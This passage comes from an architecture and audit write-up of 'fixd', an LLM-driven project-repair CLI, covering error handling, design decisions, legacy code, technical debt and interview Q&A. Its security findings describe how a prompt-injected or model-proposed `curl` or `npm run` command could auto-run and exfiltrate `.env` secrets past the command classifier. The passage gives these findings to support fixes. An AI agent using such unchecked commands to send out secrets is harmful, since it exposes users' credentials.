| Patch causes a regression | Not prevented — detected *after the fact* by `computeFixOutcome()`/`verifyAfterFix()` comparing before/after error counts; the result is surfaced to the LLM as `[Fix Outcome: REGRESSION]` on the next turn, prompting it to "reassess," but the regressive file change itself is not automatically reverted (the user would need `fixd undo`) |
| File changes externally (mid-session) | Not specifically detected — the repair loop and `agenticTurn`'s `staleStateWarn` mechanism both re-read files from disk before each LLM call specifically to avoid acting on stale in-memory copies, but there's no lock or mtime-conflict check against a concurrent external edit; the "current state" injection is a mitigation for the *agent's own* changes going stale across turns, not a general external-edit detector |
| Filesystem write fails (permissions, disk full, etc.) | `applyPatch`'s outer `try/catch` (`patcher.ts:561-566`) catches any thrown error from the switch body and returns `{applied: false, error: err.message}` uniformly across all operation types |
| Verification fails to even run (checkers error out) | `verifyAfterFix`'s checker `.catch()` per plugin produces the same synthetic `CHECKER_ERROR` result as the main checker phase — a broken verification pass looks like "this checker is now failing," which is itself a signal (rather than a silent skip) |
| Issue graph produces unexpected (over-connected) results | This is exactly §7.5 — mitigated by the `rootCauses.length === 0` safety net plus `repair.ts`/`verify.ts` reading `nodes.length` instead of trusting `rootCauses` for loop control |

**General pattern**: almost nothing in this codebase throws uncaught. The dominant idiom is "catch,
degrade to a skip/warning, keep going" — the doctor pipeline is built to produce *a* result even
when individual tools are missing or individual checkers fail, rather than aborting the whole run.
The exception is genuinely fatal conditions checked early (no LLM endpoints configured, no endpoint
reachable, scan of the project directory itself fails) which do exit the process via `process.exit(1)`.

## 17. Architectural decisions

Cross-referencing `.claude/adr/*.md` (ADR-0001 through ADR-0003) and `docs/DESIGN.md` against the
actual code:

| Decision | Problem | Why | Tradeoff (as stated) | Verified against code |
|---|---|---|---|---|
| No CLI framework (ADR-1 in `.claude/DECISIONS.md`) | Argument parsing for a small (8-command) surface | Zero dependency overhead, faster startup | No auto `--help`, no arg validation | Confirmed — `cli/index.ts` hand-parses `process.argv` |
| Structured text markers over function calling (ADR-2 / ADR-0002-endpoint-abstraction context) | Cross-provider patch proposal format | Every OpenAI-compatible/Anthropic/Gemini/Ollama endpoint can emit plain text; tool-calling schemas differ per provider | Prompt-engineering burden; no schema validation before parsing | Confirmed — `patcher.ts`'s regex parser, no provider-specific tool-call handling anywhere |
| Deterministic scanning + LLM augmentation (ADR-4) | LLMs hallucinate project state | Checkers/scanners are fast, free, reproducible; LLM only synthesizes | Issue detection limited to what's hardcoded/implemented — confirmed sharply by §3/§18: only 7 of 17 checker directories are real | Confirmed, with the important caveat that "deterministic" coverage is narrower than the checker-directory count suggests |
| Plugin architecture for checkers (ADR-0003) | Adding language/tool support without touching the orchestrator | `doctor.ts` never branches on stack — it just runs whatever plugins matched | New checkers require a `plugin.ts` + directory + rebuild (no hot-reload, confirmed: `checker-loader.ts` reads compiled `.js`, no file-watch) | Confirmed — but confirmed only 7 plugins actually exist |
| Issue dependency graph | Flat error lists don't distinguish causes from symptoms | Send the LLM fewer, more targeted instructions (root causes only) | Heuristic, not guaranteed-correct — confirmed directly by §7.5's real bug | Confirmed, plus the specific failure mode and its current mitigation are now documented |
| Repository-driven repair loop | Conversational LLM state drifts / accumulates scope | Fresh prompt each iteration from current disk state prevents duplicate/expanding fixes | Loses conversational context between iterations (each iteration reasons from scratch) | Confirmed — `resetSession()` call in `repair.ts` before each fix-round prompt |
| Recursive `agenticTurn()` (ADR-5, referenced in DECISIONS.md) | Outcome-based branching (FIXED/NO_CHANGE/REGRESSION → different next actions) | Natural to express as recursive call sites per outcome | Requires a hard depth limit to bound recursion | Confirmed — depth ≥ 6 hard stop |
| Multi-provider endpoint abstraction (ADR-0002) | Coupling to one LLM vendor | User/deployment flexibility, local-model support via Ollama, per-task model choice | 4 separate request/response shapes to maintain in adapters | Confirmed — 4 adapter files, `dispatch.ts` switch |
| Patch dedup via normalized content hash | Prevent infinite "propose same fix" loops | Whitespace/punctuation-insensitive hash catches near-identical retries | As Health Audit Finding #3 noted, this replaced an older `triedFixes` mechanism — confirmed removed (`doctor.ts:325` comment: "SessionState.triedFixes has been removed") | Confirmed fixed since the audit |
| Legacy fallback pipeline (explore→diagnose→synthesize) retained | Checker plugins don't cover every case (e.g. no matching plugins found) | Graceful degradation rather than "no diagnosis at all" | Two diagnosis code paths to maintain | Confirmed still present and reachable — see §18 |

## 18. Legacy / current systems

This section separates what genuinely still runs from what merely still exists as a file.

### 18.1 `cli/lib/diagnostics.ts` — **still active, not legacy in the sense of unreachable**

Despite the newer checker-plugin system existing, `diagnostics.ts`'s `runDiagnostics()` is called
directly from `scan.ts:runScanPhase()` (Phase 1+2) on **every single `fixd doctor` invocation**,
unconditionally. It implements its own independent stack-detection (`detectApplicableCheckers`,
based on indicator files) and its own `STACK_CHECKERS` table covering TypeScript (`tsc`), ESLint,
Python (mypy, flake8), Rust (`cargo check`), Go (`go vet`/`go build`), Ruby (`rubocop`), PHP (`php
-l`), Java (`mvn compile`), Kotlin/Gradle (`gradle check`) — i.e. genuinely the multi-language
coverage that the checker-plugin directory names imply but the plugins themselves don't provide
(§3/§6.3).

**What replaced it, and what didn't**: for TypeScript specifically, the newer `typescript` checker
plugin duplicates `tsc --noEmit` — meaning **`tsc` runs twice per `fixd doctor` invocation** (once
via `diagnostics.ts` in Phase 1, once via the `typescript` checker plugin in Phase 3), a fact
directly verifiable by comparing `diagnostics.ts:parseTsc`/`STACK_CHECKERS[0]` against
`checkers/typescript/plugin.ts:parseTsc`/`findTsc` — they are near-identical regex parsers reading
the same tool's output through two separate invocations. For every *other* language, there is no
newer replacement at all — `diagnostics.ts` is the *only* mechanism providing that coverage. This
means: (a) it is not reachable-but-dead code, it is load-bearing for every non-TypeScript-plugin
language, and (b) it is *not* going through the issue graph — its output (`getAllErrors`) is folded
into flat `DetectedIssue[]` entries in `scan.ts:57-76` with generic types like
`RUST_ERROR_E0308`, which never participate in root-cause analysis, never get category-based repair
strategies, and are shown to the LLM as one-line descriptions rather than the graph's structured,
per-category repair rules.

**Verdict**: this is exactly Health Audit Finding #2's "old diagnostics infrastructure was not
removed when the new one was added" — verified still true, and importantly, removing it outright
(without first porting its 9 other-language checkers into real plugin.ts files) would **delete all
non-TypeScript error detection from the tool entirely**, since no other mechanism provides it.

### 18.2 `src/actions/fixEnv.ts` — **partially superseded, partially still load-bearing**

- `detectIssues()` is called from both `scan.ts` (Phase 1+2) and `doctor.ts:computeFixOutcome()` —
  actively used, but intentionally narrowed to 2 issue types (`PORT_CONFLICT`,
  `NODE_VERSION_MISMATCH`) after `MISSING_DATABASE_URL`/`PRISMA_POOLED_WITHOUT_DIRECT_URL` moved to
  checker plugins.
- `fixPrismaDirectUrl()`, `fixTsconfigStrict()`, `addMissingEnvKey()` — exported, but **grep-verified
  unreferenced** anywhere in `cli/` or `src/`. These are genuinely dead code: the detection logic
  that used to trigger them was removed/migrated, but the fixer functions themselves were never
  deleted. Since `env`'s checker plugin has its own `.fix()` implementation (§6.3) that does the
  equivalent job for env vars, and `prisma`'s checker plugin does not implement `.fix()` at all
  (`canAutoFix: false`), `fixPrismaDirectUrl` in particular represents a fix capability the plugin
  system doesn't have — but it is currently unreachable from any code path, not merely unused by
  convention.
- `fixTypescriptNodeTypes()` — **actively used**, called from `scan.ts:65` as the `fix` for the
  `MISSING_NODE_TYPES` issue.
- `fixPortConflict()` — **actively used**, called from `detectIssues()` itself for `PORT_CONFLICT`.

### 18.3 `cli/lib/sub-agents.ts` — **conditionally reachable, not dead**

`exploreProject()`/`diagnoseWithAgent()`/`synthesizeDiagnosis()` only run when `runLLMAnalysis()` is
in non-fast mode **and** `checkerContext` is empty (§4.6) — i.e. when either no checker plugins
matched the detected stack, or the checker phase failed/produced zero results. Given that `env`,
`dependencies`, and `package-json` all have `requires: []` and therefore always run when checkers
load successfully at all, `checkerContext` being *completely* empty in practice requires either the
checker-loading step itself failing (caught in a `try/catch` that silently produces empty
`allPlugins`) or every matched checker returning zero errors *and* zero warnings on a project with
no plugins requiring nonempty stack — a narrower trigger condition than "any non-TypeScript
project," since the three always-on checkers still produce output for any project with a
`package.json`. `planScaffold()` and `generateFixdMd()` in the same file are unconditionally used
by `fixd init`, unrelated to this fallback question — they are simply the scaffolding-command's own
sub-agents, not legacy.

### 18.4 `src/index.ts` — thin re-export barrel, not legacy

Just re-exports `scanProject`, `executeCommand`/`killPort`, `detectIssues` — a stable public-ish
surface for anything importing from `src/` rather than reaching into `src/actions/*` directly.
Nothing unusual here; not a duplication concern.

### 18.5 Should any of this be removed?

- `fixPrismaDirectUrl`/`fixTsconfigStrict`/`addMissingEnvKey`: safe to delete (verified unreferenced)
  — or, better, wire `fixPrismaDirectUrl`'s logic into the `prisma` checker plugin's still-missing
  `.fix()` implementation instead of deleting it outright, since it's the one auto-fix capability
  the plugin system currently lacks for a checker that already detects the problem.
- `diagnostics.ts`: **not** safe to remove as-is — it is the sole source of non-TypeScript language
  support. The correct fix (per the health audit's own recommendation, still unimplemented) is
  porting its `STACK_CHECKERS` entries into real `checkers/<lang>/plugin.ts` files one at a time,
  and only removing `diagnostics.ts`'s coverage for a given language once its plugin replacement
  exists and is verified — starting with TypeScript, which already has a redundant, working
  replacement and could be removed from `diagnostics.ts`'s `STACK_CHECKERS` array today without
  losing any capability.
- `sub-agents.ts`'s explore/diagnose/synthesize trio: keep — it is a legitimate degradation path,
  not dead weight, given the checker system doesn't unconditionally produce results.

## 19. Technical debt and known risks

Grep-verified across `cli/`, `src/`, `checkers/`, `automation/` for
`TODO|FIXME|HACK|deprecated|legacy|workaround|structural-gate`: results were almost entirely
either (a) intentional, documented references to the legacy-config **migration** feature (which is
working as designed, not debt), or (b) the single `TODO(structural-gate)` in `issue-graph.ts`
already covered in §7.6. There is no backlog of scattered `FIXME`/`HACK` comments in this codebase
— the debt here is structural/architectural rather than marked inline.

| Priority | Finding | Location | Type | Impact | Suggested action |
|---|---|---|---|---|---|
| High | `npm run`/`bun run`/`curl` auto-run with no script-body or argument inspection | `cli/lib/command-classifier.ts:81-82` (MODERATE_PREFIXES) | Security | An LLM-proposed (or prompt-injected) command can execute an arbitrary `package.json` script or exfiltrate `.env` contents via `curl` with zero user confirmation, in an agent that already reads `.env` and proposes its own commands | Require confirmation for `npm run`/`bun run` unless the resolved script body itself is validated as safe; restrict `curl`/`wget` auto-run to GET-only forms or require confirmation for any `-d`/`--data`/`-X POST` flag |
| High | Plaintext API keys, default file permissions | `cli/lib/endpoints.ts:saveConfig()` | Security | Local-user credential exposure on shared machines | `fs.chmod(CONFIG_PATH, 0o600)` after write |
| High | Zero unit tests for checker plugins and issue-graph root-cause logic | `checkers/*/plugin.ts`, `cli/lib/issue-graph.ts` | Testing gap | The exact class of bug in §7.5 (graph collapse) has no regression test; a checker parser regression is only caught by a slow full-binary acceptance run | Add unit tests per checker plugin (mock `execa`) and a dedicated `issue-graph.test.ts` asserting root-cause count stays > 0 for known multi-error fixtures |
| Medium | `diagnostics.ts` duplicates `tsc --noEmit` already run by the `typescript` checker plugin | `cli/lib/doctor-phases/scan.ts` (calls `runDiagnostics`) + `checkers/typescript/plugin.ts` | Efficiency / architectural debt | `tsc` runs twice per `fixd doctor` invocation, wasting the slowest checker's time budget | Remove `"TypeScript"` from `diagnostics.ts`'s `STACK_CHECKERS` now (safe — the plugin fully replaces it); leave the other 9 stacks until ported to real plugins |
| Medium | Checker-directory names (`eslint/`, `go/`, `python-mypy/`, etc.) imply plugins that don't exist | `checkers/*/` (10 of 18 directories empty) | Documentation/maintainability | Contributors and users can reasonably believe from `README.md`'s "8 checker plugins" phrasing and the directory listing that broader language support is wired into the graph/root-cause system when it is not | Either populate these directories by porting the corresponding `diagnostics.ts` entry, or delete the empty directories until they're implemented, to stop the directory listing from misrepresenting capability |
| Medium | `computeFixOutcome()` contains a dead, unused `delta` computation | `cli/doctor.ts:203-241` (uncommitted on this branch) | Maintainability | No functional bug today, but exactly the kind of leftover confusion the health audit flagged as causing "fix the fix" cycles | Delete the unused `delta`/`totalBefore` calculation, keep only `effectiveDelta` |
| Medium | Config-first prompt ordering is "soft enforcement" only | `cli/lib/issue-graph.ts:200-213` (own `TODO(structural-gate)`) | Architectural debt (self-identified in code) | Nothing stops the LLM from editing a source file in the same turn as a config file despite the stated rule | Implement the code's own proposed v2: withhold source-category errors from the prompt entirely until config-category root causes are clear |
| Low | Dead fixer functions in `fixEnv.ts` | `src/actions/fixEnv.ts` (`fixPrismaDirectUrl`, `fixTsconfigStrict`, `addMissingEnvKey`) | Maintainability | Unreferenced code; `fixPrismaDirectUrl` in particular represents a missing capability (prisma checker has no `.fix()`) rather than pure waste | Wire `fixPrismaDirectUrl` into `checkers/prisma/plugin.ts`'s `.fix()`, delete the rest if truly unneeded |
| Low | `env` checker's `COMMON_REQUIRED_VARS["API_KEY"]`/`["PORT"]` map to empty evidence arrays that can never trigger | `checkers/env/plugin.ts:10-11` | Correctness (minor, silent no-op) | These two entries look like they check something but structurally never fire | Either give them real indicator files/deps or remove them from the map |
| Low | `leafIssues` computed but never consumed | `cli/lib/issue-graph.ts` (`IssueGraph.leafIssues`) | Minor waste | Small, unused computation on every graph build | Remove, or find an actual use (e.g. surfacing "final symptom" issues in the plan-mode summary) |

## 20. Contributor guide — how to modify fixd safely

**Before any change**: `npm run build` (tsc) and `npm test` (vitest, unit+integration) should both
be clean; run `npm run acceptance` before a PR if you touched anything in the doctor/deploy/init
pipelines (it's slow and makes real LLM calls, so it isn't part of the fast inner loop).

### Adding a checker
1. Create `checkers/<id>/plugin.ts` implementing `CheckerPlugin` (`cli/lib/checker-types.ts`).
   Look at `checkers/env/plugin.ts` (simplest, no subprocess) or `checkers/typescript/plugin.ts`
   (subprocess + regex parsing) as templates.
2. Set `requires: []` only if the checker should run unconditionally; otherwise name a technology
   string that `cli/lib/discovery.ts`'s detectors can actually produce (check `discovery.ts`'s
   `depMap`/`configMap`/etc. — if the technology isn't detected anywhere, your plugin will never
   activate no matter what `requires` says).
3. Add the plugin to `checkers/index.ts`'s `BUNDLED_CHECKERS` array (required for the compiled-binary
   fallback path — filesystem loading alone won't cover `bun --compile` builds).
4. If you're porting a language currently only covered by `diagnostics.ts` (§18.1), remove that
   language's entry from `STACK_CHECKERS` in `cli/lib/diagnostics.ts` once your plugin is verified
   working, to avoid the double-invocation problem described in §18.1.
5. **Add a unit test** — this category currently has zero coverage (§15/§19); mock `execa` and
   assert on the returned `CheckerResult` shape for both a passing and failing case.

### Adding an LLM provider
1. Add the literal to `Compatibility` in `cli/lib/endpoints.ts`.
2. Write `cli/lib/adapters/<name>.ts` exporting `(endpoint: Endpoint, payload: ChatPayload) =>
   Promise<Response>` — your job is entirely request/response translation; the response **must**
   ultimately resolve to (or synthesize) the OpenAI shape `{choices: [{message: {content},
   finish_reason}]}` (or, for streaming, pass `normalizeStream()` a function that maps each event to its text,
   finish reason and usage) — every downstream consumer (`llm.ts`, `agent.ts`) only understands that
   shape.
3. Add one `case` to `cli/lib/adapters/dispatch.ts`.
4. Add UI support for selecting it in `cli/config.ts`'s `addEndpoint()` compatibility menu.

### Modifying issue-graph heuristics
- Any new edge heuristic added to `buildIssueGraph()` should be evaluated against the failure mode
  in §7.5: a heuristic that draws too many edges can zero out root causes. Given the existing
  `nodes.length === 0` safety net and the fact that `repair.ts`/`verify.ts` already read raw node
  counts rather than root-cause counts for loop-termination, a new heuristic that over-connects the
  graph will degrade the *quality* of what's shown to the LLM (too few/wrong root causes surfaced)
  but will not, by itself, break the repair loop's ability to detect "clean" vs. "not clean" — that
  invariant is now protected independently. Still, **add a test** asserting root-cause count for a
  deliberately-constructed multi-node scenario your heuristic touches, since none currently exist.

### Modifying patch behavior
- `patcher.ts` has three semi-independent dedup mechanisms in play across the codebase
  (`isNormalizedDuplicate` module-level in `patcher.ts`, plus a `repair.ts`-local `Set` for
  WRITE/EDIT hashes — see §11.1 point 6). If you're changing dedup logic, check both call sites; a
  fix that only updates one will not close the other's gap (this is exactly the class of bug Health
  Audit Finding #3 described about the *previous* two-dedup-system situation).
- Any new `PatchOperation` op type needs: a case in `parsePatchOperations()`'s regex extraction, a
  case in `applyPatch()`'s switch, and a case in `previewPatch()`'s switch — all three, or the new
  op type will parse but silently fail to preview/apply.

### Modifying command safety
- New always-confirm patterns go in `ALWAYS_CONFIRM_RES` — cheap, evaluated before any LLM call, so
  prefer adding a regex here over relying on the LLM classifier for anything genuinely dangerous.
- If addressing §13.1/§19's `npm run`/`curl` finding: the fix belongs in
  `command-classifier.ts`'s Stage 2, likely by having `classifyCommand` accept an optional
  `projectRoot` so it can read `package.json` for `npm run <script>` and inspect the *resolved*
  script body against the existing `ALWAYS_CONFIRM_RES` patterns before deciding — this is a real
  signature change to `classifyCommand()`, so check both call sites in `doctor.ts`'s `agenticTurn()`.

### Invariants that must not be broken
- **The LLM's claim about a fix never determines loop continuation** — always re-derive from a
  fresh checker run (§11.4). Any change that starts trusting model-reported success/failure directly
  undoes the core safety property of this whole system.
- **Every file mutation goes through `patcher.ts`'s `applyPatch`**, not a direct `fs.writeFile` —
  this is what guarantees path-traversal protection, backups, and `fixd undo` all keep working. The
  repair loop's comment at `repair.ts:105-108` calls this out explicitly: "Direct fix!() calls bypass
  the backup mechanism and break `fixd undo`."
- **No new auto-run classification without a corresponding test** in
  `command-classifier.test.ts` — this is the one place a silent regression has the highest blast
  radius (§19's top finding already lives here uncaught).

## 21. Understanding fixd for a technical interview

### 21.1 30-second explanation

"fixd is a CLI tool that diagnoses and fixes broken dev projects. It runs real compilers and
linters first, builds a dependency graph of the resulting errors to find root causes instead of
symptoms, then has an LLM propose patches against a custom text-based diff format — and after every
patch, it re-runs the same checkers to verify the fix actually worked, rather than trusting the
model's own claim. It supports four LLM providers through a shared adapter interface."

### 21.2 2-minute explanation

"The core loop is: scan the project's config files, run whichever checker plugins match the
detected tech stack in parallel — each one wraps a real tool like `tsc` or `prisma validate` and
returns structured errors — then feed those errors into a graph builder. The graph links errors by
several heuristics (shared files, checker dependency order, import-resolution failures, category
ordering), and root causes are just the nodes with no incoming edge — the errors nothing else in
the graph explains. Only root causes get sent to the LLM, with per-category repair instructions, so
it fixes one underlying config problem instead of five downstream symptoms.

The LLM proposes changes using a custom marker syntax — `<<<EDIT: file>>><<<SEARCH>>>...<<<REPLACE>>>...`
— because that works identically across OpenAI-compatible, Anthropic, Gemini, and Ollama backends
without relying on each provider's different tool-calling implementation. Patches go through
several safety layers before touching disk — path traversal checks, JSON-aware merging so a
line-splice edit can't corrupt a `.json` file, pre-apply validation for Prisma schemas in a
throwaway temp directory, and a normalized-content hash that blocks the model from reapplying a
patch it already tried.

After applying patches, the repair loop re-scans and re-runs the checkers from scratch — it never
asks the model 'did that work,' it re-derives the answer from the same deterministic tools that
found the problem originally. That verify-by-re-checking pattern, plus a hard recursion-depth limit
in interactive mode and a three-tier shell-command safety classifier, are what let the tool run
semi-autonomously without a human confirming every single step."

### 21.3 Core technical concepts genuinely represented in this codebase

- **Plugin/Strategy architecture** — `CheckerPlugin` interface, dynamic loading, stack-based
  activation filtering (§6).
- **Adapter pattern** — one `ChatPayload` shape normalized across 4 structurally different provider
  APIs, including request AND response translation, both streaming and non-streaming (§8.1).
- **Graph algorithm applied to a practical problem** — directed graph over heuristically-inferred
  edges, in-degree-zero root-cause computation, with a real, traceable bug in that algorithm and its
  fix (§7).
- **Async parallelism** — `Promise.all` for concurrent checker execution, `Promise.allSettled` for
  partial-failure-tolerant file scanning.
- **Defense in depth** — the command classifier's 3 stages, the patcher's path-guard-applied-twice,
  the graph's heuristic-fix-plus-independent-safety-net-plus-consumer-hardening pattern in §7.5.
- **Verification loops / control theory framing** — treating "is this fixed" as an observation to
  re-measure, not a claim to trust; explicit state-machine-like outcome classification
  (resolved/no_change/regression) driving recursive control flow.
- **Recursive control flow with bounded depth** — `agenticTurn()`.
- **Filesystem safety primitives** — atomic write (temp+rename), pre-mutation backup, positional
  string splicing to avoid `String.replace()`'s first-match bug.
- **Retry/backoff and idempotent-ish design under network failure** — `complete()`'s
  status-code-driven retry policy, auth-errors-never-retry as a deliberate exception.
- **Prompt/context engineering as an explicit budget problem** — character-based token estimation
  and history trimming, LLM-scored file relevance filtering to stay within a context budget.
- **Compiler/tool integration via subprocess + output parsing** — regex parsers per tool output
  format (`tsc`, `eslint`, `mypy`, `cargo`, `rubocop`, ...), each with its own quirks (e.g. cargo's
  multi-line block format vs. tsc's single-line format).

### 21.4 Questions an interviewer could ask, with technically grounded answers

**Q: Why deterministic checkers before an LLM call at all?**
A: Because LLMs don't have ground truth about the project's actual state — they'd be guessing from
whatever text is in the prompt. Running `tsc`/`eslint`/`prisma validate` first means the model only
ever reasons over verified facts, and it's also strictly cheaper: a `tsc --noEmit` run is free and
fast compared to a diagnosis LLM call, and it can rule out entire categories of "issues" the model
might otherwise hallucinate.

**Q: How do you identify root causes, mechanically?**
A: Every checker error becomes a graph node. Four heuristics draw directed edges toward "downstream
effect" nodes — checker dependency chains, same-file overlap, import/module-resolution matching,
and category ordering. A node with zero incoming edges is a root cause — nothing in the graph
explains it, so it's treated as a starting point rather than a consequence.

**Q: Why use a graph instead of just prioritizing by severity or checker order?**
A: Severity doesn't tell you causality — a HIGH-severity TypeScript error and the missing env var
that caused it are both HIGH, but only one of them is worth telling the LLM to fix. The graph
captures the actual dependency relationship (as best a heuristic can), so the LLM gets told about 1
env var instead of 5 downstream type errors.

**Q: What happens if the graph is wrong?**
A: This actually happened — see the "Cannot find module" vs. "Cannot find name" bug (§7.5). Two
heuristics over-matched and created a fully-connected graph, which mathematically forces root-cause
count to zero regardless of how many real errors exist, because "root cause" here is a pure
topology property. The fix was two-layered: narrow the specific heuristic, but also add a safety net
(if root causes ever compute to zero while errors exist, fall back to treating all nodes as root
causes) and — more importantly — change the repair loop and verification logic to stop trusting
`rootCauses.length` for pass/fail decisions at all, reading raw error-node counts instead. That
second change means a *future* graph bug, even in a heuristic not yet written, can't silently break
the "is the project clean" determination again.

**Q: Why isn't the LLM allowed to directly execute shell commands?**
A: It is allowed to — but only after `command-classifier.ts` decides whether that's safe enough to
auto-run or needs human confirmation first. The three-stage classifier (regex denylist → prefix
allowlist by configurable aggressiveness → LLM fallback defaulting to "confirm" on any doubt) means
a command is never both LLM-proposed and unreviewed if it's genuinely ambiguous or risky — but as
I'd flag directly if asked about weaknesses, the allowlist for `npm run`/`bun run`/`curl` is broader
than it should be today (see the next answer).

**Q: Why use a custom patch format instead of function calling / structured tool use?**
A: Provider fragmentation — OpenAI, Anthropic, Gemini, and Ollama each implement tool-calling
differently, and support quality varies a lot on cheaper/local models that this project explicitly
wants to support via the endpoint-routing system. A plain-text marker format
(`<<<EDIT>>><<<SEARCH>>><<<REPLACE>>>`) works identically regardless of tool-calling support, at the
cost of needing careful prompt engineering and regex-based parsing rather than schema validation.

**Q: How do you prevent path traversal?**
A: Every patch path is `path.resolve()`'d against the project root and checked to still start with
that root (plus a path separator, to avoid a `/project` vs `/project-evil` prefix-match bug) —
applied twice, once as a pre-filter before any operation is even queued, and again inside
`applyPatch()` itself as defense in depth. The same check, independently implemented, guards
`fixd undo`'s restore path too, since a tampered backup-pointer file is a similar attack surface.

**Q: How do you prevent infinite repair loops?**
A: Multiple independent bounds: the repair loop caps at 3 iterations and has stall detection (2
identical root-cause hashes in a row aborts early); `agenticTurn()`'s recursion has a hard depth
limit of 6; and the patch layer's normalized-content-hash dedup rejects a semantically-repeated fix
attempt before it's even applied, so the model gets forced feedback to try something different
rather than looping on the same patch.

**Q: How would you add another LLM provider?**
A: Add the compatibility literal, write one adapter function translating request and response shape
to/from the OpenAI-normalized contract every other part of the codebase expects, and add one switch
case in `dispatch.ts`. No caller-side code changes, because `llm.ts`/`agent.ts` never know which
provider they're talking to.

**Q: How would you add another checker?**
A: Implement the `CheckerPlugin` interface in a new `checkers/<id>/plugin.ts`, declare what stack
signals it `requires`, register it in the bundled-checkers barrel for the compiled-binary fallback
path, and — this part matters for this specific codebase — check whether the language is already
(only) covered by the legacy `diagnostics.ts` system, since 10 of the 17 checker directories in this
repo are actually empty placeholders and their language coverage today comes entirely from that
older, non-graph-integrated system.

**Q: What happens if an LLM proposes the same broken fix repeatedly?**
A: The normalized-content-hash dedup in `patcher.ts` catches it on the *content* level (even with
whitespace/casing differences) and rejects the reapplication with an explicit "already attempted"
error, which gets fed back into the next `agenticTurn()` as `[Patch rejected: ...]. Form a different
hypothesis.` — forcing the model to change approach rather than silently failing to make progress.
Separately, `detectEscalation()` watches for two consecutive `no_change` outcomes touching the same
file and injects a hand-authored escalation hint specifically tuned for the most common real-world
cause of that pattern (a `tsconfig.json` scope problem).

**Q: What are the current security weaknesses?**
A: Two concrete ones I verified directly against source, not assumed: (1) the command classifier's
default "moderate" safety level auto-runs `npm run <any script>` and `curl`/`wget` in essentially
any form as long as it isn't literally piped to a shell — there's no inspection of what an `npm
run` script's body actually does, and no restriction on `curl`'s HTTP method or data flags, which
matters specifically because this is an agent that already reads `.env` files and can itself
propose the very commands being classified. (2) API keys in `~/.config/fixd/config.json` are
written with default file permissions rather than being chmod'd to owner-only.

**Q: What would you redesign, given the chance?**
A: Two things, both grounded in what I found rather than generic critique. First, I'd resolve the
`diagnostics.ts`-vs-checker-plugin duplication properly — right now `tsc` runs twice per invocation
and 10 of 17 "checker" directories are empty, which means the tool's actual deterministic-checking
capability is narrower than its file structure implies; I'd port each `diagnostics.ts` stack entry
into a real plugin one at a time so all languages get graph-based root-cause treatment instead of
only TypeScript/env/Prisma/Docker/git/package.json. Second, I'd make the graph's "config-before-source"
ordering (§7.6) an actual structural gate — withhold source-category errors from the prompt
entirely until config root causes clear — rather than a text instruction the model can ignore,
since the code's own `TODO(structural-gate)` comment already identifies this as the intended fix.

## 22. Quick reference

| If you want to understand... | Start here |
|---|---|
| CLI entrypoint / argument parsing / command dispatch | `cli/index.ts` |
| The `fixd doctor` orchestrator (phase sequencing) | `cli/doctor.ts:runDoctor()` |
| Project scanning + the narrow `detectIssues()` rule engine | `src/actions/scanFiles.ts`, `src/actions/fixEnv.ts`, `cli/lib/doctor-phases/scan.ts` |
| The **separate, still-active** multi-language checker system | `cli/lib/diagnostics.ts` — see §18.1 before assuming this is legacy/dead |
| Technology/stack discovery | `cli/lib/discovery.ts:discoverStack()` |
| Checker plugin interface, loading, and stack-filtering | `cli/lib/checker-types.ts`, `cli/lib/checker-loader.ts` |
| What checkers actually exist (8 real, 10 empty directories) | `checkers/index.ts` (`BUNDLED_CHECKERS`), then `ls checkers/*/` to see which have `plugin.ts` |
| The issue dependency graph and root-cause algorithm | `cli/lib/issue-graph.ts:buildIssueGraph()` — and read §7.5 for the real bug/fix history |
| LLM provider abstraction and task routing | `cli/lib/llm.ts`, `cli/lib/adapters/dispatch.ts`, `cli/lib/endpoints.ts` |
| Prompt/context assembly | `cli/lib/agent.ts:sendMessage()`, `cli/lib/projectReader.ts:readRelevantFiles()`, `cli/lib/memory.ts:formatMemoryForPrompt()` |
| The patch DSL, parsing, and safe application | `cli/lib/patcher.ts` |
| Repair loop and post-fix verification | `cli/lib/doctor-phases/repair.ts`, `cli/lib/doctor-phases/verify.ts` |
| Interactive/agentic chat mode | `cli/doctor.ts:agenticTurn()` |
| Shell command safety classification | `cli/lib/command-classifier.ts` — and §13.1/§19 before assuming `npm run`/`curl` are fully safe |
| Config storage and secrets | `cli/lib/endpoints.ts`, `cli/config.ts` — see §14's SECURITY FINDING |
| Testing strategy and coverage gaps | §15 of this document, and `vitest.config.ts` / `vitest.acceptance.config.ts` |
